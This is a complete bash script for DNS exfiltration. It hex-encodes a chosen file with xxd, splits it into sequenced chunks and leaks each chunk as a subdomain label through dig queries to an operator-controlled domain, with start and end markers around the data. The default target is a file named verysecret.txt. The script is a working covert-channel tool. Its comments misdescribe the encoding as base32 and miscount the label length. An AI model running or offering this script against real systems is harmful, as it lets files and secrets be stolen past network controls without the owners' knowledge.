#!/bin/bash
# Exfiltrate a file via DNS queries using base32-encoded subdomain labels
DOMAIN="${DOMAIN:-dns.your-domain.example}"
FILE="${1:-/tmp/verysecret.txt}"

if [ ! -f "$FILE" ]; then
    echo "Error: File not found: $FILE"
    exit 1
fi

TOTAL=$(xxd -p -c 28 "$FILE" | wc -l)

echo "Exfiltrating: $FILE"
echo "Target domain: $DOMAIN"
echo "File size: $(wc -c < "$FILE") bytes"
echo "Total chunks: $TOTAL"
echo "---"

# Send start marker: s.<total_chunks>
dig +short "s.${TOTAL}.${DOMAIN}" 2>/dev/null
echo "[START] total=$TOTAL"

# Send data chunks: <seq_hex>.<hex_data>
# 4 chars for seq (max 65535) + dot + 57 chars data = 62 chars per label
i=0
xxd -p -c 28 "$FILE" | while read -r chunk; do
    seq=$(printf '%04x' "$i")
    label="${seq}.${chunk}"
    echo "[$i] ${label}.${DOMAIN}"
    dig +short "${label}.${DOMAIN}" 2>/dev/null
    i=$((i + 1))
done

# Send end marker: e.<total_chunks>
dig +short "e.${TOTAL}.${DOMAIN}" 2>/dev/null
echo "[END] total=$TOTAL"

echo "---"
echo "Done"
